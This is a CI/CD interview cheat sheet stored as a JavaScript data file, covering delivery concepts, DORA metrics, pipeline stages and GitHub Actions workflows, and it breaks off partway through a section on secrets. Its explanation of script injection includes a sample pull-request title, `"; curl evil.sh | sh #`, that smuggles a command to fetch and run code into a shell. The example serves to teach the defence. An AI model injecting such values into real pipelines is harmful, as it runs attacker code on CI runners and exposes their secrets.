/* Dev Recall — CI/CD interview cheat sheet.
   Sources consulted: GitHub Actions docs (docs.github.com: workflow syntax, reusable workflows,
   dependency caching, OIDC, secure use), action repos (actions/checkout, setup-node, cache,
   upload-artifact, attest, aws-actions/configure-aws-credentials), dora.dev, Jenkins Pipeline docs,
   GitLab CI docs, Argo CD and Flux docs, Terraform docs, slsa.dev, sigstore.dev, Martin Fowler on
   CI and feature toggles, and common question lists (roadmap.sh, GeeksforGeeks, InterviewBit).
   Written in our own words. Every snippet with `out` is executed by tools/check.mjs and must print
   exactly that output. YAML workflows here have no `out`; they are illustrative but valid. */
DR.register({
  id: "ci-cd",
  module: "devops",
  title: "CI/CD",
  sub: "Pipelines, GitHub Actions, Jenkins, deployment strategies, GitOps and supply-chain security",
  lang: "yaml",
  intro: "CI/CD questions check whether you can **ship safely and often**: what CI, continuous delivery and continuous deployment really mean, what a good pipeline looks like, and how you release and roll back without downtime. Expect to read or write a **GitHub Actions** workflow, explain secrets, OIDC and least-privilege tokens, compare deployment strategies, and talk about supply-chain security. Read the 15-minute revision first, then use **Quiz** mode and answer out loud.",
  quick: [
    "**CI** = merge small changes to the main branch often; every push is built and tested automatically. **Continuous delivery** = every green build is releasable, but a human presses deploy. **Continuous deployment** = every green build goes to production automatically.",
    "DORA has **five** delivery metrics: change lead time, deployment frequency, failed deployment recovery time (throughput) and change fail rate, deployment rework rate (instability). Speed and stability go together.",
    "Typical stages: checkout → install → lint/static checks → unit tests → build → security scans → package artifact → deploy to staging → integration/E2E → deploy to prod. Fail fast: cheap checks first.",
    "**Build once, deploy many**: build one immutable artifact (image by digest), promote the same artifact through environments; only config changes.",
    "Test pyramid: many fast unit tests, fewer integration tests, very few E2E tests. Flaky tests destroy trust: quarantine, fix, never just add retries.",
    "GitHub Actions: workflow (`.github/workflows/*.yml`) → triggered by **events** (`on:`) → **jobs** (run in parallel on separate runners unless `needs:`) → **steps** (`run:` shell or `uses:` action).",
    "`strategy.matrix` fans one job into many (OS × version). `actions/cache` reuses dependencies between runs; `upload-artifact` / `download-artifact` pass files between jobs.",
    "Set `permissions:` explicitly; start from `contents: read` and grant only what a job needs. `GITHUB_TOKEN` is short-lived and expires when the job ends.",
    "**OIDC**: grant `id-token: write`, the job gets a signed JWT, the cloud trusts GitHub's issuer and swaps it for short-lived credentials. No long-lived cloud keys in secrets.",
    "Reusable workflow (`on: workflow_call`) reuses whole **jobs**; composite action (`runs.using: composite`) reuses **steps** inside a job.",
    "`concurrency:` with `cancel-in-progress: true` cancels outdated runs; use it per branch for CI and without cancel for deploys so they queue instead.",
    "Jenkins: `Jenkinsfile` in the repo. **Declarative** (`pipeline { }`) is structured and validated; **scripted** (`node { }`) is full Groovy. Builds run on **agents**, not the controller.",
    "Deployment strategies: recreate (downtime), rolling (gradual replace), blue-green (instant switch, double infra), canary (small % first), A/B (experiment by user segment), shadow (mirror traffic, responses discarded).",
    "Decouple **deploy** from **release** with feature flags. Roll back fast (previous artifact) or roll forward (small fix); DB migrations must be backward compatible (**expand → migrate → contract**).",
    "**GitOps**: Git holds desired state; an in-cluster agent (Argo CD, Flux) pulls and reconciles, fixing drift. Terraform in CI: `plan` on PR, reviewed `apply` of the saved plan on merge.",
    "Supply chain: SAST, SCA, DAST, secret scanning, SBOM, sign artifacts (cosign keyless), provenance (SLSA), and pin third-party actions to a full commit **SHA**."
  ],
  groups: [
    {
      g: "Foundations",
      items: [
        {
          id: "ci-vs-cd", t: "CI vs continuous delivery vs continuous deployment", level: "basic",
          tldr: "CI keeps the main branch always integrated and tested; delivery keeps it always releasable; deployment releases it automatically.",
          points: [
            "**Continuous Integration (CI)**: developers merge small changes into a shared main branch at least daily. Each push triggers an automated build and test run, so integration problems show up in minutes, not at the end of a sprint.",
            "**Continuous Delivery**: extends CI so every change that passes the pipeline is in a **deployable state**. Production deploy is a business decision, usually one click or one approval.",
            "**Continuous Deployment**: no manual gate. Every change that passes all automated checks goes to production. It needs strong tests, monitoring, feature flags and fast rollback.",
            "CI is a **practice**, not a tool. Running Jenkins on a long-lived feature branch that merges once a month is not CI.",
            "The core rule of CI: **a broken main build is the team's top priority**. Fix or revert within minutes."
          ],
          table: {
            title: "The three terms side by side",
            head: ["", "Continuous Integration", "Continuous Delivery", "Continuous Deployment"],
            rows: [
              ["Goal", "Detect integration bugs early", "Always releasable", "Release every good change"],
              ["Ends at", "Tested build/artifact", "Artifact ready for prod (staging verified)", "Running in production"],
              ["Prod deploy", "Not covered", "Manual trigger or approval", "Automatic"],
              ["Needs", "Automated build + tests, frequent merges", "Plus deploy automation, env parity", "Plus high test confidence, monitoring, flags, auto rollback"],
              ["Typical fit", "Every team", "Regulated or scheduled releases", "SaaS / web services with mature pipelines"]
            ]
          },
          code: {
            title: "Minimal CI workflow (.github/workflows/ci.yml)",
            src: `name: CI
on:
  push:
    branches: [main]
  pull_request:

permissions:
  contents: read

jobs:
  test:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-node@v7
        with:
          node-version: 24
          cache: npm
      - run: npm ci
      - run: npm run lint
      - run: npm test`
          },
          tips: [
            "Many people say “CD” without saying which one. In an interview, say both names and pick the one you mean.",
            "Continuous deployment does not mean no control. Control moves into automated gates: tests, canary analysis, feature flags."
          ],
          qa: [
            ["What is the difference between continuous delivery and continuous deployment?", "Both build on CI and keep every change **production-ready**. In **continuous delivery** the final deploy to production is a manual decision (a button or an approval). In **continuous deployment** there is no manual step: every change that passes the pipeline goes live automatically.\nDelivery suits regulated or scheduled releases; deployment suits teams with strong automated tests, monitoring and fast rollback."],
            ["Is using a CI server the same as doing CI?", "No. **CI is a practice**: everyone integrates small changes into main at least daily, and every integration is verified by an automated build. A CI server on long-lived feature branches that merge rarely gives you automated builds, but not continuous integration."],
            ["What should happen when the main build breaks?", "Fixing it becomes the **team's top priority**. The person who broke it reverts or fixes within minutes, and others stop merging on top of red. A long-red main branch blocks everyone and hides new failures behind old ones."]
          ]
        },
        {
          id: "dora", t: "Benefits & DORA metrics", level: "basic",
          tldr: "CI/CD shrinks batch size, which makes delivery faster and safer; DORA metrics measure both.",
          points: [
            "Benefits: faster feedback, smaller and safer changes, less merge pain, repeatable deploys, fewer manual errors, quicker recovery, and an audit trail of what shipped when.",
            "DORA (DevOps Research and Assessment) now uses **five** software delivery metrics, split into **throughput** and **instability**.",
            "Throughput: **change lead time** (commit to running in prod), **deployment frequency**, **failed deployment recovery time** (formerly MTTR).",
            "Instability: **change fail rate** (deploys needing immediate fix or rollback) and **deployment rework rate** (unplanned deploys caused by production incidents).",
            "DORA's research finds **speed and stability are not a trade-off**: top performers are good at all five.",
            "Use metrics per service to improve, not as targets for comparing teams (Goodhart's law)."
          ],
          table: {
            title: "DORA metrics",
            head: ["Metric", "Group", "What it tells you", "How CI/CD improves it"],
            rows: [
              ["Change lead time", "Throughput", "How long a commit waits to reach users", "Automated pipeline, small PRs, no manual hand-offs"],
              ["Deployment frequency", "Throughput", "How often you ship", "Cheap, safe, automated deploys"],
              ["Failed deployment recovery time", "Throughput", "How fast you recover from a bad deploy", "One-click rollback, flags, good monitoring"],
              ["Change fail rate", "Instability", "% of deploys that need a fix or rollback", "Tests, canaries, small batches"],
              ["Deployment rework rate", "Instability", "% of deploys that are unplanned incident fixes", "Better quality gates, smaller changes"]
            ]
          },
          tips: [
            "Older material lists **four keys** with MTTR. If asked, mention the four, then note that DORA renamed MTTR and added rework rate.",
            "Lead time is measured from **commit**, not from ticket creation. Ticket-to-prod is a broader “cycle time”."
          ],
          qa: [
            ["What are the DORA metrics?", "DORA measures software delivery with **throughput** metrics (change lead time, deployment frequency, failed deployment recovery time) and **instability** metrics (change fail rate, deployment rework rate). Classic material calls the first four the “four keys” with MTTR.\nTogether they show whether a team ships fast **and** safely."],
            ["Doesn't deploying more often increase risk?", "Not if each deploy is small. **Smaller batches** are easier to test, review and roll back, and the cause of a failure is obvious. DORA data shows high-frequency teams also have lower change fail rates and faster recovery."],
            ["How would you start improving a team with weekly manual releases?", "Measure the current DORA numbers first. Then automate the build and tests on every PR, create one **immutable artifact**, script the deploy, and deploy to staging automatically. Add monitoring and a rollback path, then increase frequency step by step. Fix the slowest stage of the value stream first."]
          ]
        },
        {
          id: "pipeline-stages", t: "Pipeline stages", level: "basic",
          tldr: "A pipeline is an ordered set of automated gates; cheap, fast checks run first so failures surface quickly.",
          points: [
            "**Source**: a push, PR or tag triggers the pipeline. Checkout the exact commit.",
            "**Build**: install dependencies (locked versions), compile/transpile, produce a build output.",
            "**Static checks**: lint, format check, type check. Seconds to run, catch many bugs.",
            "**Test**: unit tests, then integration tests with real dependencies (often service containers), then a small E2E/smoke suite.",
            "**Security scan**: SAST, dependency (SCA) scan, secret scan, container image scan, IaC scan.",
            "**Package & publish**: create a versioned artifact (container image, jar, npm package), push it to a registry, attach SBOM and signature.",
            "**Deploy**: staging automatically, then production (approval, canary or automatic), followed by smoke tests and monitoring."
          ],
          tips: [
            "Order for **fail fast**: lint and unit tests before slow E2E. Run independent stages in parallel.",
            "Keep the pipeline definition **in the repo** (pipeline as code) so it is reviewed and versioned with the app."
          ],
          qa: [
            ["Walk me through a CI/CD pipeline you would build for a web service.", "On every PR: checkout, install with a lockfile, lint and type check, unit tests, build, integration tests with a database container, SAST and dependency scan. On merge to main: build a **container image tagged with the commit SHA**, scan it, generate an SBOM, sign it and push it. Deploy that same image to staging, run smoke and E2E tests, then promote to production with a canary or an approval. Watch metrics and roll back automatically on errors."],
            ["Why should lint and unit tests run before E2E tests?", "To **fail fast**. Lint and unit tests take seconds and catch most mistakes. E2E tests are slow and expensive. Running cheap checks first gives developers feedback quickly and saves runner minutes."],
            ["What makes a pipeline good?", "It is **fast** (under about 10 minutes for PR feedback), **reliable** (no flaky failures), **reproducible** (pinned tools, lockfiles, same artifact everywhere), **secure** (least privilege, no long-lived secrets) and **visible** (clear logs, test reports, notifications)."]
          ],
          hood: {
            impl: "A pipeline is a DAG of jobs. Each gate either passes the same artifact forward or stops the line.",
            diagram: `PR / push
   │
   ▼
┌──────────┐   ┌──────────┐   ┌──────────┐
│  Lint /  │   │   Unit   │   │   SAST   │   parallel, fast
│  types   │   │  tests   │   │   SCA    │
└────┬─────┘   └────┬─────┘   └────┬─────┘
     └──────────────┼──────────────┘
                    ▼
            ┌───────────────┐
            │ Build & sign  │  image:sha-1a2b3c (by digest)
            └───────┬───────┘
                    ▼
            ┌───────────────┐   smoke / E2E
            │    Staging    │──────────────┐
            └───────┬───────┘              │ fail → stop
                    ▼ approval / canary    │
            ┌───────────────┐              │
            │  Production   │◄─────────────┘ rollback = old digest
            └───────────────┘`,
            points: [
              "Every arrow carries the **same artifact**; only environment config changes between boxes.",
              "Gates later in the pipeline are slower and more realistic, so they should fail rarely if earlier gates are good."
            ]
          }
        },
        {
          id: "artifacts-versioning", t: "Build artifacts & versioning", level: "basic",
          tldr: "Build once, version it uniquely, store it immutably and promote the same artifact everywhere.",
          points: [
            "An **artifact** is the deployable output of a build: container image, jar/war, wheel, npm package, binary, static bundle.",
            "**Build once, deploy many**: rebuilding per environment risks different dependencies and makes testing meaningless.",
            "Make artifacts **immutable**. Never overwrite `1.4.0`. Reference images by **digest** (`@sha256:…`) for exact identity; tags like `latest` can move.",
            "Version schemes: **SemVer** `MAJOR.MINOR.PATCH` for libraries and APIs; **commit SHA** or build number for services; often both (`1.4.0+sha.1a2b3c`).",
            "Automate versions from git: tags, Conventional Commits with tools like semantic-release or release-please.",
            "Store artifacts in a registry (GHCR, ECR, Artifactory, Nexus). CI run artifacts (`upload-artifact`) are for short-term hand-off, not releases."
          ],
          table: {
            title: "Versioning options",
            head: ["Scheme", "Example", "Good for", "Watch out"],
            rows: [
              ["SemVer", "`2.3.1`", "Libraries, public APIs", "Needs discipline about breaking changes"],
              ["Commit SHA", "`sha-1a2b3c4`", "Services, traceability", "Not human-ordered"],
              ["Build number", "`build-812`", "Internal ordering", "Tied to one CI system"],
              ["CalVer", "`2026.12.1`", "Apps with time-based releases", "Says nothing about compatibility"],
              ["Mutable tag", "`latest`, `main`", "Local dev only", "Not reproducible; never deploy by it"]
            ]
          },
          code: {
            title: "Build an image once, tag by SHA, keep the digest",
            src: `jobs:
  build:
    runs-on: ubuntu-latest
    permissions:
      contents: read
      packages: write          # push to GHCR
    outputs:
      digest: \${{ steps.push.outputs.digest }}
    steps:
      - uses: actions/checkout@v7
      - uses: docker/setup-buildx-action@v4
      - uses: docker/login-action@v4
        with:
          registry: ghcr.io
          username: \${{ github.actor }}
          password: \${{ secrets.GITHUB_TOKEN }}
      - id: push
        uses: docker/build-push-action@v7
        with:
          push: true
          tags: ghcr.io/\${{ github.repository }}:sha-\${{ github.sha }}
          cache-from: type=gha
          cache-to: type=gha,mode=max

  deploy-staging:
    needs: build
    runs-on: ubuntu-latest
    steps:
      - run: echo "deploying ghcr.io/\${{ github.repository }}@\${{ needs.build.outputs.digest }}"`
          },
          tips: [
            "Secrets and environment URLs belong in runtime config, not baked into the artifact, otherwise you cannot promote it.",
            "GHCR image names must be lowercase; `github.repository` can contain uppercase letters, so lowercase it in real pipelines."
          ],
          qa: [
            ["What does “build once, deploy many” mean and why does it matter?", "You build **one artifact** per commit and promote that exact artifact from dev to staging to production, changing only configuration. If you rebuilt per environment you could get different dependency versions, so what you tested is not what you ship."],
            ["Why deploy by image digest instead of tag?", "Tags are **mutable**: someone can push a new image as `v1.2` or `latest`. A **digest** is a content hash, so it always points to the same bytes. It gives reproducible deploys, exact rollbacks and makes signatures meaningful."],
            ["How do you version a microservice vs a library?", "A library uses **SemVer**, because consumers need to know about breaking changes. A service is usually versioned by **commit SHA** or build number, since its contract is its API, which is versioned separately (e.g. `/v2`). Many teams tag images with both."]
          ]
        },
        {
          id: "test-pyramid", t: "Test pyramid in CI & flaky tests", level: "basic",
          tldr: "Lots of fast unit tests, fewer integration tests, few E2E tests, and zero tolerance for flakiness.",
          points: [
            "**Unit** tests: one function or class, no network or disk, milliseconds. Run on every push.",
            "**Integration** tests: real database, queue or HTTP boundary. Use service containers or Testcontainers. Run on every PR.",
            "**E2E / UI** tests: full system through the UI or public API. Slow and brittle; keep a small set of critical user journeys.",
            "Add **contract tests** (e.g. Pact) between services so you can avoid huge shared E2E environments.",
            "A **flaky test** passes and fails on the same code. Common causes: timing/sleeps, shared state, test order, real time and time zones, network calls, race conditions, resource limits.",
            "Handle flakiness: detect (re-run on main, track failure rates), **quarantine** (move out of the blocking suite with a ticket and owner), fix the root cause, and bring it back."
          ],
          table: {
            title: "Pyramid levels in CI",
            head: ["Level", "Share", "Speed", "When in CI"],
            rows: [
              ["Unit", "Most (~70%)", "ms", "Every push, first"],
              ["Integration / contract", "Some (~20%)", "seconds", "Every PR"],
              ["E2E / UI", "Few (~10%)", "minutes", "PR critical paths, post-deploy smoke"],
              ["Performance / DAST", "Targeted", "minutes–hours", "Nightly or pre-release"]
            ]
          },
          code: {
            title: "Integration tests with a service container",
            src: `jobs:
  integration:
    runs-on: ubuntu-latest
    services:
      postgres:
        image: postgres:17
        env:
          POSTGRES_PASSWORD: test
        ports: ["5432:5432"]
        options: >-
          --health-cmd pg_isready
          --health-interval 5s
          --health-retries 10
    env:
      DATABASE_URL: postgres://postgres:test@localhost:5432/postgres
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-node@v7
        with: { node-version: 24, cache: npm }
      - run: npm ci
      - run: npm run test:integration`
          },
          tips: [
            "Blanket automatic retries hide real race conditions. If you retry, report the flake and track it.",
            "The anti-pattern is the **ice-cream cone**: mostly manual and E2E tests, few unit tests. It is slow and flaky."
          ],
          qa: [
            ["What is the test pyramid and how does it map to a pipeline?", "Many fast **unit** tests at the bottom, fewer **integration** tests in the middle and a few **E2E** tests at the top. In CI, unit tests run first on every push, integration tests on every PR, and a small E2E smoke suite on PRs or right after deploy. The cheaper the test, the earlier and more often it runs."],
            ["How do you deal with flaky tests?", "First **measure**: track which tests fail without code changes. Then **quarantine** them out of the blocking suite with an owner and a deadline, so main stays trustworthy. Fix the root cause: remove sleeps in favour of waiting for conditions, isolate data, fake time, mock the network. Retries are a short-term patch, never the fix."],
            ["Why are flaky tests so harmful?", "They destroy **trust** in the pipeline. People start re-running and ignoring red builds, so real failures slip through. They also waste runner time and slow everyone's merges."]
          ]
        }
      ]
    },
    {
      g: "GitHub Actions",
      items: [
        {
          id: "gha-basics", t: "Workflows, events, jobs, steps & runners", level: "basic",
          tldr: "An event triggers a workflow; its jobs run on runners; each job runs steps in order.",
          points: [
            "A **workflow** is a YAML file in `.github/workflows/`. It has triggers (`on:`), optional `env`, `permissions`, `concurrency`, and one or more **jobs**.",
            "**Events**: `push`, `pull_request`, `workflow_dispatch` (manual, with inputs), `schedule` (cron, UTC), `release`, `workflow_call` (reusable), `workflow_run`, `repository_dispatch`. Filter with `branches`, `tags`, `paths`.",
            "**Jobs** run **in parallel** by default, each on a fresh runner. `needs:` creates ordering and lets a job read another job's outputs.",
            "**Steps** run sequentially in the same runner and share the workspace. A step is either `run:` (shell command) or `uses:` (an action).",
            "**Actions** are reusable units: JavaScript, Docker container or composite. Reference them as `owner/repo@ref` or a local path `./.github/actions/x`.",
            "**Runners**: GitHub-hosted (fresh VM per job, `ubuntu-latest`, `windows-latest`, `macos-latest`, larger runners) or **self-hosted** (your machines, selected by labels)."
          ],
          table: {
            title: "GitHub-hosted vs self-hosted runners",
            head: ["", "GitHub-hosted", "Self-hosted"],
            rows: [
              ["Maintenance", "None; images updated by GitHub", "You patch OS, tools, scaling"],
              ["Clean state", "Fresh VM for every job", "Persists between jobs unless ephemeral"],
              ["Cost", "Per-minute (free quota)", "Your infra cost"],
              ["Network", "Public internet", "Can reach private networks"],
              ["Hardware", "Standard and larger runners, GPU options", "Anything (ARM, GPU, big RAM)"],
              ["Security", "Isolated per job", "Risky on public repos; fork PRs could run code on your machine"]
            ]
          },
          code: {
            title: "Triggers, filters and a manual input",
            src: `name: Build
on:
  push:
    branches: [main]
    tags: ["v*"]
    paths-ignore: ["docs/**", "**.md"]
  pull_request:
    branches: [main]
  schedule:
    - cron: "0 3 * * 1"          # Mondays 03:00 UTC
  workflow_dispatch:
    inputs:
      environment:
        type: choice
        options: [staging, production]
        default: staging

jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
      - name: Show context
        run: |
          echo "event=\${{ github.event_name }} ref=\${{ github.ref }}"
          echo "target=\${{ inputs.environment || 'none' }}"`
          },
          tips: [
            "Workflows triggered by events created with `GITHUB_TOKEN` (e.g. a push from a workflow) do **not** start new runs, except `workflow_dispatch` and `repository_dispatch`. This prevents infinite loops.",
            "`schedule` runs only on the default branch and uses UTC.",
            "For self-hosted runners use **ephemeral** runners (one job per runner) and never attach them to public repos."
          ],
          qa: [
            ["Explain the structure of a GitHub Actions workflow.", "A **workflow** file is triggered by **events** in `on:`. It contains **jobs**; each job picks a runner with `runs-on` and runs **steps** in order. Steps are shell commands (`run`) or reusable **actions** (`uses`). Jobs run in parallel unless you link them with `needs`."],
            ["Do steps in different jobs share files?", "No. Each job gets a **fresh runner**, so the filesystem is not shared. Pass data with **job outputs** for small values and `upload-artifact` / `download-artifact` for files. Steps inside the same job do share the workspace."],
            ["When would you choose self-hosted runners?", "When jobs need **private network access** (internal databases, on-prem), special hardware (GPU, ARM, lots of RAM), or when volume makes hosted minutes expensive. You then own patching, autoscaling (e.g. Actions Runner Controller on Kubernetes) and isolation, and should use ephemeral runners."],
            ["What is the difference between `pull_request` and `pull_request_target`?", "`pull_request` runs in the context of the PR merge commit; for forks it gets **no secrets** and a read-only token. `pull_request_target` runs in the context of the **base branch** with secrets and a write token. Checking out and running fork code inside `pull_request_target` is a classic way to leak secrets, so avoid it or never execute PR code there."]
          ],
          hood: {
            impl: "GitHub turns an event into a run, queues each job, and a runner agent long-polls for work, executes steps and streams logs back.",
            diagram: `push / PR / cron / dispatch
          │
          ▼
┌──────────────────────┐   matches on: filters?
│ GitHub Actions       │── no ──► nothing runs
│ service              │
└─────────┬────────────┘
          │ yes: create workflow run, build job graph
          ▼
┌──────────────────────┐        ┌──────────────────────┐
│ job: lint            │        │ job: test (matrix)   │
│ queued for label     │        │ 3 jobs queued        │
└─────────┬────────────┘        └─────────┬────────────┘
          ▼                               ▼
┌──────────────────────┐        ┌──────────────────────┐
│ runner VM            │        │ runner VMs           │
│ 1 download actions   │        │ each: fresh disk,    │
│ 2 run steps in order │        │ own GITHUB_TOKEN     │
│ 3 stream logs back   │        │                      │
└──────────────────────┘        └──────────────────────┘`,
            points: [
              "The runner application connects **outbound** to GitHub, so self-hosted runners do not need inbound firewall rules.",
              "A new `GITHUB_TOKEN` is minted per job with the permissions you declared and expires when the job finishes."
            ]
          }
        },
        {
          id: "gha-matrix-cache", t: "Matrix builds, caching & artifacts", level: "mid",
          tldr: "Matrix fans a job out across combinations; cache speeds up repeat work; artifacts move files between jobs.",
          points: [
            "`strategy.matrix` creates one job per combination. Use `include` to add or extend combinations and `exclude` to drop some. A run can have up to **256** matrix jobs.",
            "`fail-fast` (default `true`) cancels the other matrix jobs when one fails. Set `false` to see all failures. `max-parallel` limits concurrency.",
            "**Cache** (`actions/cache` or the `cache:` input of setup actions) restores directories like `~/.npm` by **key**. Build the key from the OS and a hash of the lockfile; `restore-keys` give partial matches.",
            "Cache facts: entries unused for **7 days** are evicted; default repo limit is **10 GB**. PR caches are scoped to the PR, while caches from the default branch are visible to all branches.",
            "**Artifacts** (`upload-artifact` / `download-artifact`) store build outputs, test reports and coverage per run, with configurable `retention-days`.",
            "Cache = speed (safe to miss). Artifact = data you need (build output passed to deploy, reports for humans)."
          ],
          table: {
            title: "Cache vs artifact",
            head: ["", "Cache", "Artifact"],
            rows: [
              ["Purpose", "Speed up repeat work", "Keep or hand off outputs"],
              ["Typical content", "Dependencies, build caches", "dist/, binaries, test reports"],
              ["Lookup", "By key across runs", "By name within (or for) a run"],
              ["If missing", "Job still works, just slower", "Downstream job fails"],
              ["Lifetime", "Evicted after 7 days unused", "`retention-days` (default up to 90)"]
            ]
          },
          code: {
            title: "Matrix + cache + artifact",
            src: `jobs:
  test:
    runs-on: \${{ matrix.os }}
    strategy:
      fail-fast: false
      matrix:
        os: [ubuntu-latest, windows-latest]
        node: [22, 24]
        include:
          - os: ubuntu-latest
            node: 24
            coverage: true
        exclude:
          - os: windows-latest
            node: 22
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-node@v7
        with:
          node-version: \${{ matrix.node }}
      - uses: actions/cache@v6
        with:
          path: ~/.npm
          key: npm-\${{ runner.os }}-\${{ hashFiles('**/package-lock.json') }}
          restore-keys: npm-\${{ runner.os }}-
      - run: npm ci
      - run: npm test -- --coverage=\${{ matrix.coverage == true }}
      - if: matrix.coverage
        uses: actions/upload-artifact@v7
        with:
          name: coverage
          path: coverage/
          retention-days: 7`
          },
          tips: [
            "Do not cache `node_modules` across OS or Node versions; cache the package manager's download cache instead and run `npm ci`.",
            "Artifact names must be unique within a run since upload-artifact v4; matrix jobs need names like `report-\${{ matrix.os }}`."
          ],
          qa: [
            ["How do you test against several OS and language versions?", "Use a **matrix**: `strategy.matrix` with lists like `os` and `node`. GitHub creates one job per combination and runs them in parallel. Use `include`/`exclude` to tune combinations and `fail-fast: false` if you want to see every failing combo."],
            ["How do you design a good cache key?", "Include everything that changes the cached content: **OS**, tool version and a **hash of the lockfile** (`hashFiles('**/package-lock.json')`). Add `restore-keys` with a shorter prefix so a near match is restored when the lockfile changes. Then the install step only downloads the delta."],
            ["What is the difference between a cache and an artifact?", "A **cache** is an optimisation keyed across runs; if it is missing the job still works. An **artifact** is an output you need: a build passed from the build job to the deploy job, or test reports for people to download."]
          ]
        },
        {
          id: "gha-flow", t: "needs, outputs, if conditions & concurrency", level: "mid",
          tldr: "`needs` builds the job graph, `if` decides whether something runs, `concurrency` decides how many run at once.",
          points: [
            "`needs: [a, b]` waits for jobs and skips this job if any of them failed, unless its `if` uses a status function.",
            "Job **outputs**: a step writes `name=value` to `$GITHUB_OUTPUT`, the job maps it under `outputs:`, and a later job reads `needs.<job>.outputs.<name>`.",
            "`if:` works on jobs and steps. Status functions: `success()` (default), `failure()`, `always()`, `cancelled()`. Example: `if: failure()` to notify on errors.",
            "Common conditions: `github.ref == 'refs/heads/main'`, `github.event_name == 'push'`, `startsWith(github.ref, 'refs/tags/v')`, `contains(github.event.pull_request.labels.*.name, 'deploy')`.",
            "`concurrency.group` allows only one running plus one pending run per group. `cancel-in-progress: true` cancels the running one when a new one arrives.",
            "Also useful: `timeout-minutes` (default 360 per job), `continue-on-error`, and `defaults.run.shell` / `working-directory`."
          ],
          code: {
            title: "Job graph with outputs, conditions and concurrency",
            src: `on:
  push:
    branches: [main]
  pull_request:

concurrency:
  group: ci-\${{ github.workflow }}-\${{ github.ref }}
  cancel-in-progress: \${{ github.event_name == 'pull_request' }}

jobs:
  version:
    runs-on: ubuntu-latest
    outputs:
      tag: \${{ steps.v.outputs.tag }}
    steps:
      - id: v
        run: echo "tag=sha-\${GITHUB_SHA::7}" >> "$GITHUB_OUTPUT"

  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
      - run: npm ci && npm test

  deploy:
    needs: [version, test]
    if: github.event_name == 'push' && github.ref == 'refs/heads/main'
    runs-on: ubuntu-latest
    concurrency:
      group: deploy-production
      cancel-in-progress: false      # queue deploys, never cut one in half
    steps:
      - run: echo "deploy \${{ needs.version.outputs.tag }}"

  notify:
    needs: [test, deploy]
    if: failure()
    runs-on: ubuntu-latest
    steps:
      - run: echo "pipeline failed for \${{ github.sha }}"`
          },
          tips: [
            "A job that `needs` a **skipped** job is also skipped by default. Use `if: always() && needs.x.result != 'failure'` style checks when you need finer control.",
            "Do not put untrusted input like `github.event.pull_request.title` straight into `run:` with `\${{ }}`; it is **script injection**. Pass it through `env:` and quote the variable."
          ],
          qa: [
            ["How do you pass a value from one job to another?", "Write it in a step with `echo \"name=value\" >> \"$GITHUB_OUTPUT\"`, expose it under the job's `outputs:`, then in the downstream job declare `needs: thatjob` and read `needs.thatjob.outputs.name`. For files, use artifacts instead."],
            ["What does `concurrency` do and when do you cancel in progress?", "It groups runs so only **one runs at a time** per group (plus one pending). For PR CI, use a group per branch with `cancel-in-progress: true` so a new push cancels the outdated run. For deploys, use a fixed group like `deploy-production` **without** cancel, so deploys queue and are never interrupted halfway."],
            ["How do you run a cleanup or notification step even if earlier steps failed?", "Use a status function in `if`: `if: always()` runs regardless, `if: failure()` only on failure. Without one, the implicit `success()` skips the step after a failure."],
            ["What is script injection in GitHub Actions?", "`\${{ }}` expressions are expanded **before** the shell runs, so a PR title like `\"; curl evil.sh | sh #` becomes code. The fix is to pass untrusted values via `env:` (`TITLE: \${{ github.event.pull_request.title }}`) and use `\"$TITLE\"` in the script."]
          ]
        },
        {
          id: "gha-secrets-envs", t: "Secrets, variables, environments & GITHUB_TOKEN permissions", level: "mid",
          tldr: "Store secrets encrypted, scope them to environments with approvals, and give every job the least token permissions it needs.",
          points: [
            "**Secrets** (`secrets.X`) are encrypted, masked in logs, and set at org, repo or environment level. **Variables** (`vars.X`) are plain config (region, URLs).",
            "Secrets are **not** passed to workflows triggered from **fork PRs** (only a read-only `GITHUB_TOKEN`). Reusable workflows get secrets only when passed explicitly or with `secrets: inherit`.",
            "**Environments** (e.g. `staging`, `production`) hold their own secrets and **protection rules**: required reviewers, wait timer, allowed branches/tags. A job with `environment: production` pauses until approved.",
            "`GITHUB_TOKEN` is an automatic, per-job installation token scoped to the repo. It expires when the job finishes.",
            "Set `permissions:` at workflow level (read-only) and widen per job. Once you list any permission, every unlisted one becomes `none`.",
            "Common scopes: `contents` (code, releases), `pull-requests`, `issues`, `packages` (GHCR), `id-token: write` (OIDC), `security-events` (code scanning upload), `attestations`."
          ],
          table: {
            title: "Where to keep what",
            head: ["Thing", "Store as", "Why"],
            rows: [
              ["Cloud credentials", "Nothing: use OIDC", "No long-lived key to leak"],
              ["Third-party API token", "Environment secret", "Only deploy jobs after approval can read it"],
              ["Region, URL, feature toggle", "Variable (`vars`)", "Not sensitive; visible and editable"],
              ["Repo write access in a job", "`GITHUB_TOKEN` + `permissions`", "Short-lived, scoped, auto-rotated"],
              ["Cross-repo access", "GitHub App token", "Fine-grained and short-lived, better than a PAT"]
            ]
          },
          code: {
            title: "Least privilege + protected environment",
            src: `permissions:
  contents: read                   # default for every job

jobs:
  release-notes:
    runs-on: ubuntu-latest
    permissions:
      contents: write              # only this job may create a release
    steps:
      - uses: actions/checkout@v7
      - run: gh release create "$TAG" --generate-notes
        env:
          GH_TOKEN: \${{ secrets.GITHUB_TOKEN }}
          TAG: \${{ github.ref_name }}

  deploy:
    runs-on: ubuntu-latest
    environment:
      name: production             # waits for required reviewers
      url: https://app.example.com
    steps:
      - run: ./deploy.sh
        env:
          API_KEY: \${{ secrets.PAYMENTS_API_KEY }}   # environment secret
          REGION: \${{ vars.AWS_REGION }}`
          },
          tips: [
            "Masking only hides exact matches. A secret that is base64-encoded or split will print in clear; never echo secrets.",
            "Set the org/repo default workflow permissions to **read** so workflows without a `permissions:` block are safe by default.",
            "Use GitHub App tokens instead of personal access tokens for automation; PATs are tied to a person and are usually over-scoped."
          ],
          qa: [
            ["How do you secure the GITHUB_TOKEN?", "Apply **least privilege**: set `permissions: contents: read` at the top and grant extra scopes only on the job that needs them (e.g. `packages: write` for the publish job). Set the repo default to read-only. The token is per job and expires at the end of it, but a compromised step could still misuse its scopes during the job."],
            ["How do you add a manual approval before production?", "Create a `production` **environment** with **required reviewers** (and optionally a wait timer and allowed branches). Reference it with `environment: production` on the deploy job. The job pauses until a reviewer approves, and only then can it read the environment's secrets."],
